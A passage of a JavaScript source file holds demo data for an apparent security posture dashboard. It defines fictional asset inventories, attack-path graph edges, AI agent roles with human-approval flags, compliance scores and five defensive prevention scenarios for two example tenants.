    { id: 'd-portal', name: 'portal-web-01', domain: 'it_infra', method: 'agent_based', kind: 'Kubernetes Workload', source: 'AWS EKS + Falco', criticality: 'Critical', owner: 'Platform Engineering', sensitivity: 'Internal', exposure: 'Public HTTPS + RCE F-1042', shadow: false, orphan: false, drift: 'synced', risk_score: 94, cmdb_synced: true },
    { id: 'd-api', name: 'api.meridian.example', domain: 'easm', method: 'outside_in', kind: 'External Domain / TLS API', source: 'Outside-in CT + DNS', criticality: 'Critical', owner: 'API Gateway Team', sensitivity: 'PII / Payment', exposure: 'Internet Facing (TLS 1.3)', shadow: false, orphan: false, drift: 'synced', risk_score: 86, cmdb_synced: true },
    { id: 'd-shadow-ai', name: 'shadow-llm-proxy-02', domain: 'ai_assets', method: 'passive', kind: 'Unmanaged LLM / MCP Endpoint', source: 'Egress Traffic Analysis', criticality: 'High', owner: 'Unassigned · Shadow AI', sensitivity: 'IP / Prompt Data', exposure: 'Shadow AI (Unauthenticated)', shadow: true, orphan: false, drift: 'new_shadow_ai', risk_score: 91, cmdb_synced: false },
    { id: 'd-lg-hub', name: 'LangGraph 23-Agent SOC', domain: 'ai_assets', method: 'agent_based', kind: 'AI Agent Control Plane', source: 'Forewarn Runtime', criticality: 'Critical', owner: 'SOC Engineering', sensitivity: 'Confidential / Audit', exposure: 'Bounded Policy Gateway', shadow: false, orphan: false, drift: 'synced', risk_score: 36, cmdb_synced: true },
    { id: 'd-cust-db', name: 'cust-ledger-pg', domain: 'data_assets', method: 'correlation', kind: 'PostgreSQL Sensitive Store', source: 'Cloud + DSPM Classifier', criticality: 'Critical', owner: 'Core Banking Data', sensitivity: 'PII + PCI', exposure: 'Reachable via portal-app-role', shadow: false, orphan: false, drift: 'synced', risk_score: 88, cmdb_synced: true },
    { id: 'd-role', name: 'portal-app-role', domain: 'identities', method: 'correlation', kind: 'Cloud IAM Service Role', source: 'IAM + CloudTrail', criticality: 'High', owner: 'Platform Engineering', sensitivity: 'Privileged Creds', exposure: 'Over-scoped S3 + DB trust', shadow: false, orphan: false, drift: 'synced', risk_score: 82, cmdb_synced: true },
    { id: 'd-jkim', name: 'j.kim (DevOps)', domain: 'identities', method: 'correlation', kind: 'Privileged Human Identity', source: 'Entra ID + GitHub', criticality: 'High', owner: 'Identity Team', sensitivity: 'Admin Access', exposure: 'MFA Enabled', shadow: false, orphan: false, drift: 'synced', risk_score: 52, cmdb_synced: true },
    { id: 'd-forgotten', name: 'legacy-promo.meridian.example', domain: 'easm', method: 'outside_in', kind: 'Forgotten Staging Site', source: 'Certificate Transparency', criticality: 'Medium', owner: 'Unassigned · Orphan site', sensitivity: 'Internal', exposure: 'Expiring TLS cert · Public', shadow: true, orphan: true, drift: 'untracked_in_cmdb', risk_score: 79, cmdb_synced: false },
    { id: 'd-sbom', name: 'customer-portal (SBOM)', domain: 'code_supply', method: 'correlation', kind: 'GitHub Repo & CI/CD Pipeline', source: 'Dependabot + Trivy', criticality: 'High', owner: 'Checkout Squad', sensitivity: 'Source IP', exposure: 'CVE-2026-4102 (KEV)', shadow: false, orphan: false, drift: 'synced', risk_score: 85, cmdb_synced: true },
    { id: 'd-k8s', name: 'eks-prod-cluster-01', domain: 'cloud_saas', method: 'agentless', kind: 'Managed Kubernetes Cluster', source: 'AWS Connector', criticality: 'Critical', owner: 'Cloud Infra', sensitivity: 'Internal', exposure: 'Private Subnet', shadow: false, orphan: false, drift: 'synced', risk_score: 58, cmdb_synced: true },
    { id: 'd-saas', name: 'BuildArtifact SaaS Bucket', domain: 'cloud_saas', method: 'agentless', kind: 'Cloud SaaS Storage', source: 'Cloud API Discovery', criticality: 'Medium', owner: 'Release Ops', sensitivity: 'Build Artifacts', exposure: 'Private Signed URL', shadow: false, orphan: false, drift: 'synced', risk_score: 46, cmdb_synced: true },
    { id: 'd-ot', name: 'hq-hvac-bacnet-04', domain: 'ot_iot', method: 'passive', kind: 'Building BMS Controller', source: 'Passive SPAN Tap', criticality: 'Medium', owner: 'Facilities OT', sensitivity: 'Operational', exposure: 'Segmented OT VLAN', shadow: false, orphan: false, drift: 'synced', risk_score: 41, cmdb_synced: true },
  ],
  graph: {
    edges: [
      { from: 'd-api', to: 'd-portal', rel: 'exposes' },
      { from: 'd-portal', to: 'd-role', rel: 'assumes' },
      { from: 'd-role', to: 'd-cust-db', rel: 'reaches' },
      { from: 'd-sbom', to: 'd-portal', rel: 'builds' },
      { from: 'd-shadow-ai', to: 'd-cust-db', rel: 'queries' },
      { from: 'd-k8s', to: 'd-portal', rel: 'hosts' },
    ],
  },
  agents: [
    { name: 'Asset Discovery Agent', role: 'Continuously scans and reconciles agentless, agent, passive & EASM sources', status: 'active', metric: '12 unified assets', hitl: false },
    { name: 'Asset Classification Agent', role: 'Auto-tags criticality, inferred owner & PII/PCI/IP data sensitivity', status: 'active', metric: '12 classified · 2 unowned', hitl: false },
    { name: 'Attack Surface Sentinel', role: 'Flags external domains, shadow AI endpoints & forgotten staging hosts', status: 'active', metric: '2 shadow / external risks', hitl: false },
    { name: 'CMDB Reconciliation Agent', role: 'Stages CMDB updates; requires human approval before committing drift', status: 'waiting', metric: '1 pending HITL approval', hitl: true },
    { name: 'Exposure Prioritization Agent', role: 'Correlates CVE/KEV & attack paths, feeds Hardening & Patching', status: 'active', metric: '5 critical/high prioritized', hitl: false },
  ],
  pending_cmdb_approvals: [
    { id: 'CMDB-1', agent: 'CMDB Reconciliation Agent', action: 'cmdb_reconcile', target: 'shadow-llm-proxy-02 & legacy-promo.meridian.example', reason: 'Commit 2 newly discovered shadow AI / external assets & assign owners in CMDB', status: 'pending' },
  ],
  compliance: [
    { framework: 'NIST CSF (ID.AM)', score: 96, detail: 'Hardware, software, cloud & AI asset visibility' },
    { framework: 'ISO 27001 (A.5.9)', score: 89, detail: 'Inventory ownership & PII/PCI/IP classification' },
    { framework: 'CIS Control 1 & 2', score: 95, detail: 'Authorized assets + continuous shadow detection' },
  ],
};

export const DEMO_DISCOVERY_BY_TENANT = {
  t1: DEMO_DISCOVERY,
  t2: {
    total_assets: 12,
    new_drift_count: 4,
    shadow_count: 3,
    orphan_count: 1,
    unsynced_count: 3,
    visibility_pct: 95,
    cmdb_accuracy_pct: 88,
    domains: [
      { id: 'it_infra', label: 'IT infrastructure', desc: 'Servers, endpoints, POS gateways & retail edge', count: 2 },
      { id: 'cloud_saas', label: 'Cloud & SaaS', desc: 'AKS clusters, webhooks & shadow analytics SaaS', count: 2 },
      { id: 'easm', label: 'External attack surface', desc: 'Public storefronts, TLS certs & forgotten promos', count: 2 },
      { id: 'identities', label: 'Identities', desc: 'Store ops, Entra SPs & CI runner tokens', count: 2 },
      { id: 'ot_iot', label: 'OT / IoT', desc: 'Warehouse RFID PLCs & store kiosks (passive)', count: 1 },
      { id: 'ai_assets', label: 'AI assets', desc: 'Shopping concierge LLM, MCP server & shadow GPT', count: 2 },
      { id: 'data_assets', label: 'Data assets', desc: 'PCI cardholder vault & loyalty PII blobs', count: 1 },
      { id: 'code_supply', label: 'Code & supply chain', desc: 'Storefront SBOM & payment SDK pipelines', count: 1 },
    ],
    methods: [
      { id: 'agent_based', label: 'Agent-based', desc: 'Falco & Azure Monitor on AKS/POS', count: 2 },
      { id: 'agentless', label: 'Agentless', desc: 'Azure ARM, GCP & SaaS API discovery', count: 3 },
      { id: 'passive', label: 'Passive traffic', desc: 'OT warehouse SPAN + AI egress tap', count: 2 },
      { id: 'outside_in', label: 'Outside-in', desc: 'Storefront DNS & certificate transparency', count: 2 },
      { id: 'correlation', label: 'Correlation', desc: 'CMDB + IAM + DSPM + vuln deduplication', count: 3 },
    ],
    assets: [
      { id: 'a-chk', name: 'checkout-api-01', domain: 'it_infra', method: 'agent_based', kind: 'AKS Checkout Service', source: 'Azure AKS + Falco', criticality: 'Critical', owner: 'Payments Platform', sensitivity: 'PCI Scope', exposure: 'Public HTTPS WAF + Coupon Route', shadow: false, orphan: false, drift: 'synced', risk_score: 92, cmdb_synced: true },
      { id: 'a-shop', name: 'shop.asteria.example', domain: 'easm', method: 'outside_in', kind: 'External E-Commerce Edge', source: 'Outside-in CDN + CT', criticality: 'Critical', owner: 'Digital Storefront', sensitivity: 'PCI / PII', exposure: 'Internet Facing (TLS 1.3)', shadow: false, orphan: false, drift: 'synced', risk_score: 84, cmdb_synced: true },
      { id: 'a-shadow-gpt', name: 'marketing-unapproved-gpt', domain: 'ai_assets', method: 'passive', kind: 'Shadow AI Endpoint', source: 'Egress Proxy Tap', criticality: 'High', owner: 'Unassigned · Shadow AI', sensitivity: 'Customer PII Prompts', exposure: 'Public API · Local Key Auth', shadow: true, orphan: false, drift: 'new_shadow_ai', risk_score: 93, cmdb_synced: false },
      { id: 'a-mcp', name: 'mcp-pricing-tool-server', domain: 'ai_assets', method: 'agent_based', kind: 'MCP Agent Tool Server', source: 'Forewarn AI Inventory', criticality: 'High', owner: 'AI Merchandising', sensitivity: 'Pricing IP', exposure: 'Scoped OAuth Token', shadow: false, orphan: false, drift: 'synced', risk_score: 68, cmdb_synced: true },
      { id: 'a-vault', name: 'cardholder-vault-sql', domain: 'data_assets', method: 'correlation', kind: 'Azure SQL Sensitive Vault', source: 'Defender + DSPM', criticality: 'Critical', owner: 'PCI Compliance Team', sensitivity: 'PCI-DSS Tier 0', exposure: 'Private Endpoint + SP Trust', shadow: false, orphan: false, drift: 'synced', risk_score: 90, cmdb_synced: true },
      { id: 'a-sp', name: 'pos-settlement-sp', domain: 'identities', method: 'correlation', kind: 'Entra Service Principal', source: 'Entra ID + Activity Log', criticality: 'Critical', owner: 'Payments Platform', sensitivity: 'Privileged Creds', exposure: 'Subscription Contributor Alert', shadow: false, orphan: false, drift: 'synced', risk_score: 87, cmdb_synced: true },
      { id: 'a-patel', name: 'm.patel (Store Ops)', domain: 'identities', method: 'correlation', kind: 'Privileged Human Identity', source: 'Entra ID Sign-In', criticality: 'High', owner: 'Retail Identity', sensitivity: 'Admin Access', exposure: 'MFA Enforced', shadow: false, orphan: false, drift: 'synced', risk_score: 54, cmdb_synced: true },
      { id: 'a-promo', name: 'promo-2024.asteria.example', domain: 'easm', method: 'outside_in', kind: 'Forgotten Campaign Subdomain', source: 'Certificate Transparency', criticality: 'Medium', owner: 'Unassigned · Orphan host', sensitivity: 'Internal', exposure: 'Stale TLS · CNAME Drift', shadow: true, orphan: true, drift: 'untracked_in_cmdb', risk_score: 80, cmdb_synced: false },
      { id: 'a-sbom', name: 'asteria-storefront (SBOM)', domain: 'code_supply', method: 'correlation', kind: 'GitHub Repo & Payment CI', source: 'GitHub + Dependabot', criticality: 'High', owner: 'Checkout Squad', sensitivity: 'Source IP', exposure: 'Dependency Alert Tracked', shadow: false, orphan: false, drift: 'synced', risk_score: 79, cmdb_synced: true },
      { id: 'a-aks', name: 'aks-asteria-prod', domain: 'cloud_saas', method: 'agentless', kind: 'Azure Kubernetes Cluster', source: 'Azure ARM', criticality: 'Critical', owner: 'Cloud Infra', sensitivity: 'PCI Compute', exposure: 'VNet Integrated', shadow: false, orphan: false, drift: 'synced', risk_score: 55, cmdb_synced: true },
      { id: 'a-saas', name: 'vendor-analytics-saas', domain: 'cloud_saas', method: 'agentless', kind: 'Unmanaged SaaS App', source: 'Entra OAuth Consent', criticality: 'Medium', owner: 'Unassigned · Shadow SaaS', sensitivity: 'Order Metadata', exposure: 'Over-scoped Read Token', shadow: true, orphan: false, drift: 'new_saas_grant', risk_score: 77, cmdb_synced: false },
      { id: 'a-rfid', name: 'warehouse-rfid-plc-02', domain: 'ot_iot', method: 'passive', kind: 'OT Conveyor PLC', source: 'Passive SPAN Tap', criticality: 'Medium', owner: 'Fulfillment OT', sensitivity: 'Operational Safety', exposure: 'Segmented OT VLAN 40', shadow: false, orphan: false, drift: 'synced', risk_score: 43, cmdb_synced: true },
    ],
    graph: {
      edges: [
        { from: 'a-shop', to: 'a-chk', rel: 'exposes' },
        { from: 'a-chk', to: 'a-sp', rel: 'assumes' },
        { from: 'a-sp', to: 'a-vault', rel: 'reaches' },
        { from: 'a-sbom', to: 'a-chk', rel: 'builds' },
        { from: 'a-shadow-gpt', to: 'a-vault', rel: 'queries' },
        { from: 'a-mcp', to: 'a-chk', rel: 'deployed_on' },
        { from: 'a-aks', to: 'a-chk', rel: 'hosts' },
      ],
    },
    agents: [
      { name: 'Asset Discovery Agent', role: 'Scans Azure AKS, POS gateways, OT VLANs & SaaS OAuth apps', status: 'active', metric: '12 unified assets', hitl: false },
      { name: 'Asset Classification Agent', role: 'Auto-tags PCI DSS scope, inferred owner & AI prompt risk', status: 'active', metric: '12 classified · 3 unowned', hitl: false },
      { name: 'Attack Surface Sentinel', role: 'Flags forgotten promo domains & shadow marketing AI', status: 'active', metric: '3 shadow / external risks', hitl: false },
      { name: 'CMDB Reconciliation Agent', role: 'Stages CMDB updates; requires human approval before committing drift', status: 'waiting', metric: '1 pending HITL approval', hitl: true },
      { name: 'Exposure Prioritization Agent', role: 'Ranks PCI vault & checkout attack chains for Remediation', status: 'active', metric: '5 critical/high prioritized', hitl: false },
    ],
    pending_cmdb_approvals: [
      { id: 'CMDB-AST-1', agent: 'CMDB Reconciliation Agent', action: 'cmdb_reconcile', target: 'marketing-unapproved-gpt, promo-2024.asteria.example & vendor-analytics-saas', reason: 'Commit 3 newly discovered shadow AI / SaaS / EASM assets into Asteria CMDB', status: 'pending' },
    ],
    compliance: [
      { framework: 'NIST CSF (ID.AM)', score: 95, detail: 'Hybrid POS, AKS, OT & AI asset inventory' },
      { framework: 'ISO 27001 (A.5.9)', score: 87, detail: 'PCI/PII data classification & shadow AI tracking' },
      { framework: 'CIS Control 1 & 2', score: 93, detail: 'Continuous hardware, software & SaaS reconciliation' },
    ],
  },
};

export const PREVENTION_SCENARIOS = [
  {
    id: 'preemptive_cut',
    label: '1. Attack Path & Public Exposure Cut',
    badge: 'Preemptive',
    tone: 'green',
    agents: ['Attack Path Agent', 'Vulnerability and Exposure Agent', 'Remediation Agent', 'Verification Agent'],
    desc: 'Detects exposed datastore path in Knowledge Graph, blocks public ingress before any exploit, and verifies fix.',
  },
  {
    id: 'shadow_ai',
    label: '2. Shadow AI & LLM Key Quarantine',
    badge: 'AI Asset Defense',
    tone: 'pink',
    agents: ['Asset and Telemetry Agent', 'Policy engine', 'Remediation Agent', 'Knowledge and Learning Agent'],
    desc: 'Quarantines unmanaged LLM endpoint leaking prompts/IP, revokes local key auth, and updates Knowledge Graph.',
  },
  {
    id: 'zeroday_vpatch',
    label: '3. Zero-Day Unknown Exploit Virtual Patch',
    badge: 'Zero-Day Sub-Agent',
    tone: 'orange',
    agents: ['Identity and Behaviour Agent', 'SOC Orchestrator', 'Risk and Correlation Agent', 'Remediation Agent', 'Knowledge and Learning Agent'],
    desc: 'Spawns Zero-Day sub-agent on CVE-less shell/API behavior, applies WAF virtual patch & queues host rebuild HITL.',
  },
  {
    id: 'identity_decoy',
    label: '4. Identity Drift & Deception Canary Trap',
    badge: 'Deception + MTD',
    tone: 'amber',
    agents: ['Deception sensor', 'Threat Intelligence Agent', 'Risk and Correlation Agent', 'Remediation Agent'],
    desc: 'Catches canary credential touch, revokes privileged session via Policy Gate, and rotates Moving Target credentials.',
  },
  {
    id: 'supply_chain',
    label: '5. Supply Chain & CI/CD Branch Defense',
    badge: 'Code & SBOM',
    tone: 'violet',
    agents: ['Vulnerability and Exposure Agent', 'Identity and Behaviour Agent', 'Policy engine', 'Remediation Agent'],
    desc: 'Stops unauthorized CI runner token + KEV dependency CVE, restores branch protection, and patches build pipeline.',
  },
];
